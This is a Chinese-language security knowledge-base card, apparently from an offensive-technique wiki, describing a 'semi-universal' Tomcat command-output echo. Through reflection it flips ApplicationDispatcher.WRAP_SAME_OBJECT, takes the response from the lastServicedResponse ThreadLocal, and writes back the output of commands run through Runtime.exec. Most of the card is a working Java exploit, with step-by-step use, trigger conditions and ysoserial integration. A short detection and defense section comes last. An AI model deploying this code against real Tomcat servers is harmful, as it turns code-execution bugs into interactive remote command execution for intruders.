---
id: web-java-component-tomcat-lastservicedresponse-wrap-same-object-echo
title: Tomcat 半通用回显：翻转 ApplicationDispatcher.WRAP_SAME_OBJECT，从 lastServicedResponse ThreadLocal 取 ResponseFacade 写回命令输出
type: scenario
domain: web
path: web/java/component/tomcat
technique: tomcat-lastservicedresponse-wrap-same-object-echo
tags:
- java
- tomcat
- echo
- deserialization
- reflection
- threadlocal
- response
- servlet
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1207
  verified_at: '2026-12-14T02:54:35+08:00'
  notes: 已对照原文全文与7张图片核对：ApplicationFilterChain静态ThreadLocal字段、WRAP_SAME_OBJECT分支、ResponseFacade@6732与Response内部字段、cmd=ipconfig回显及ShiroFilter内不可用的局限均与卡内一致；原文未标注Tomcat受影响版本区间，触发条件中Tomcat8/9为原文验证环境
url: /docs/web/java/component/tomcat/web-java-component-tomcat-lastservicedresponse-wrap-same-object-echo/
draft: false
kb_aliases:
- Tomcat 半通用回显
- lastServicedRequest 回显
- lastServicedResponse 回显
- WRAP_SAME_OBJECT 回显
- TomcatEcho
- ysoserial Tomcat 回显
---

## 一句话结论

在 Tomcat 中已能执行 Java 代码但拿不到当前 response 时，可反射去掉 `final` 并翻转 `ApplicationDispatcher.WRAP_SAME_OBJECT`，让 `ApplicationFilterChain` 在调用 servlet 前把当前 request/response 写入静态 ThreadLocal；再次请求触发时从 `lastServicedResponse` 取 `ResponseFacade`，反射拿到内部 `Response` 并把 `usingWriter` 置 false，再 `getWriter().write()` 把命令输出追加进当前响应。该路径适用于 Controller/servlet 内触发，不适用于 Filter（如 Shiro）内触发。

## 原理

- **Tomcat 的请求暂存**：`ApplicationFilterChain.internalDoFilter()` 在所有 Filter 执行完、调用 `servlet.service(request, response)` 之前判断 `ApplicationDispatcher.WRAP_SAME_OBJECT`，为 true 时执行 `lastServicedRequest.set(request)`、`lastServicedResponse.set(response)`。这两个字段是 `private static final ThreadLocal`，默认开关为 false、ThreadLocal 为 null。
- **反射初始化**：用 `Field.class.getDeclaredField("modifiers")` 去掉三个字段的 `final` 修饰（JDK8 及以前可行），把 `WRAP_SAME_OBJECT` 设为 true，并把两个 ThreadLocal 字段替换为新的 `ThreadLocal` 实例。第一次触发时本次请求已错过写入点，只完成初始化；第二次请求经 Filter 链后才会写入。
- **取 response**：第二次请求触发时，`lastServicedResponse.get()` 返回 `ResponseFacade`（`HttpServletResponse` 实现），反射其 `response` 字段得到 `org.apache.catalina.connector.Response`；把 `usingWriter` 置 `Boolean.FALSE`（否则 `getWriter()` 与 `getOutputStream()` 的互斥检查会抛异常），再 `getWriter().write(命令输出)` 即写回当前 HTTP 响应。
- **为什么是“半通用”**：缓存动作发生在 Filter 链之后、servlet 之前。若代码在 Filter 内部执行（如 Shiro 的 rememberMe 反序列化在 `ShiroFilter.doFilter` 中触发），此时 ThreadLocal 尚未写入，取不到 response；而 Controller/servlet（含 JSP）内的代码执行点可用。
- **与命令来源解耦**：原文把该逻辑改造进 ysoserial 的 `CommonsCollections2/3/4TomcatEcho` 链，执行命令从请求参数读取（如 `?cmd=ipconfig`），输出直接追加到响应体。

## 触发条件

- 目标为 Tomcat（原文验证 Tomcat 8/9 系环境；Tomcat 10 的该判断逻辑有变化，未覆盖）。
- JDK 允许反射修改 `Field.modifiers`（JDK8；JDK12+ 需 Unsafe 等替代手段）。
- 已能执行任意 Java 代码（反序列化链、表达式注入等），但拿不到当前请求/响应对象。
- 触发点位于 Filter 链之后的 servlet/Controller 内；或目标此前已把 `WRAP_SAME_OBJECT` 置 true 且 ThreadLocal 已初始化（可一步完成）。
- 可至少访问触发点两次（第一次初始化开关，第二次写入并取 response）。

## 利用步骤

1. 反射获取 `org.apache.catalina.core.ApplicationDispatcher.WRAP_SAME_OBJECT`、`ApplicationFilterChain.lastServicedRequest`、`ApplicationFilterChain.lastServicedResponse` 三个静态字段。
2. 用 `Field.modifiers` 去掉 `final`，将 `WRAP_SAME_OBJECT` 置 true，并把两个 ThreadLocal 字段替换为新的 `ThreadLocal<>()`（第一次触发）。
3. 再次访问触发点：本次请求经 Filter 链后，`lastServicedRequest/Response` 已写入；从 `lastServicedResponse.get()` 取 `ResponseFacade`。
4. 反射 `ResponseFacade.response` 取 `Response`，设置 `usingWriter=false`，`getWriter().write(命令输出)`。
5. 集成到反序列化链时，把命令从请求参数读取；也可把整个逻辑放进 TemplatesImpl 静态块等执行点。

## PoC

核心代码（原文，省略 import；`lastServicedRequest.get().getParameter("cmd")` 取命令）：

```java
Field WRAP_SAME_OBJECT_FIELD = Class.forName("org.apache.catalina.core.ApplicationDispatcher")
        .getDeclaredField("WRAP_SAME_OBJECT");
Field lastServicedRequestField = ApplicationFilterChain.class.getDeclaredField("lastServicedRequest");
Field lastServicedResponseField = ApplicationFilterChain.class.getDeclaredField("lastServicedResponse");
Field modifiersField = Field.class.getDeclaredField("modifiers");
modifiersField.setAccessible(true);
modifiersField.setInt(WRAP_SAME_OBJECT_FIELD, WRAP_SAME_OBJECT_FIELD.getModifiers() & ~Modifier.FINAL);
modifiersField.setInt(lastServicedRequestField, lastServicedRequestField.getModifiers() & ~Modifier.FINAL);
modifiersField.setInt(lastServicedResponseField, lastServicedResponseField.getModifiers() & ~Modifier.FINAL);
WRAP_SAME_OBJECT_FIELD.setAccessible(true);
lastServicedRequestField.setAccessible(true);
lastServicedResponseField.setAccessible(true);

ThreadLocal<ServletResponse> lastServicedResponse =
        (ThreadLocal<ServletResponse>) lastServicedResponseField.get(null);
ThreadLocal<ServletRequest> lastServicedRequest =
        (ThreadLocal<ServletRequest>) lastServicedRequestField.get(null);
boolean WRAP_SAME_OBJECT = WRAP_SAME_OBJECT_FIELD.getBoolean(null);
String cmd = lastServicedRequest != null ? lastServicedRequest.get().getParameter("cmd") : null;
if (!WRAP_SAME_OBJECT || lastServicedResponse == null || lastServicedRequest == null) {
    lastServicedRequestField.set(null, new ThreadLocal<>());
    lastServicedResponseField.set(null, new ThreadLocal<>());
    WRAP_SAME_OBJECT_FIELD.setBoolean(null, true);
} else if (cmd != null) {
    ServletResponse responseFacade = lastServicedResponse.get();
    responseFacade.getWriter();
    java.io.Writer w = responseFacade.getWriter();
    Field responseField = ResponseFacade.class.getDeclaredField("response");
    responseField.setAccessible(true);
    Response response = (Response) responseField.get(responseFacade);
    Field usingWriter = Response.class.getDeclaredField("usingWriter");
    usingWriter.setAccessible(true);
    usingWriter.set((Object) response, Boolean.FALSE);

    String[] cmds = System.getProperty("os.name").toLowerCase().contains("win")
            ? new String[]{"cmd.exe", "/c", cmd} : new String[]{"sh", "-c", cmd};
    InputStream in = Runtime.getRuntime().exec(cmds).getInputStream();
    Scanner s = new Scanner(in).useDelimiter("\\a");
    w.write(s.hasNext() ? s.next() : "");
    w.flush();
}
```

效果：请求 `?cmd=ipconfig` 后，命令输出被追加到原 Controller 返回内容之前/之后（原文在 JSP 反序列化环境中验证成功回显）。

## 变体与关联

- 关联：[[web-java-deserialization-templatesimpl-lastservicedrequest-filter-memshell]]——同样翻转 `WRAP_SAME_OBJECT`、同样两步触发，但目标是从 `lastServicedRequest` 取 request 注入 Filter 内存马；本卡是从 `lastServicedResponse` 取 response 直接回显命令输出，sink 不同。
- 关联：[[web-java-component-tomcat8-echo-chain-requestgroupinfo-getnote-writer]]、[[web-java-component-tomcat-registry-globalrequestprocessor-active-request-echo]]——经 `RequestGroupInfo`/Registry 取活跃请求的另外两条回显路径，不依赖 Filter 链后写入，因此在 Shiro 等 Filter 内触发场景可用；本卡在 Shiro 场景不可用（原文已验证失败）。
- 变体：若目标此前已把 `WRAP_SAME_OBJECT` 置 true 且 ThreadLocal 非空，可省去第一次初始化，直接读取并回显。
- 边界：Filter 内执行、Tomcat 10 逻辑变化、JDK12+ 无法直接改 `modifiers`、或 ThreadLocal 为空（无后续请求）时不成立。

## 检测与防御

- 防御：升级 JDK（12+ 默认阻止反射修改 final 字段）与 Tomcat 10+；使用 RASP/字节码防护监控对 `ApplicationDispatcher`/`ApplicationFilterChain` 私有静态字段的反射修改与 ThreadLocal 替换。
- 加固：消除反序列化/表达式注入等代码执行入口（本手法只是回显通道）；限制 `Runtime.exec` 与命令执行 API。
- 检测：JVM 层告警对 `WRAP_SAME_OBJECT`、`lastServicedRequest/lastServicedResponse` 的反射访问；响应体出现异常命令输出（如 ipconfig/ifconfig 文本）且伴随反序列化异常；同一入口短时间两次触发（第一次 404/异常、第二次带输出）的模式。
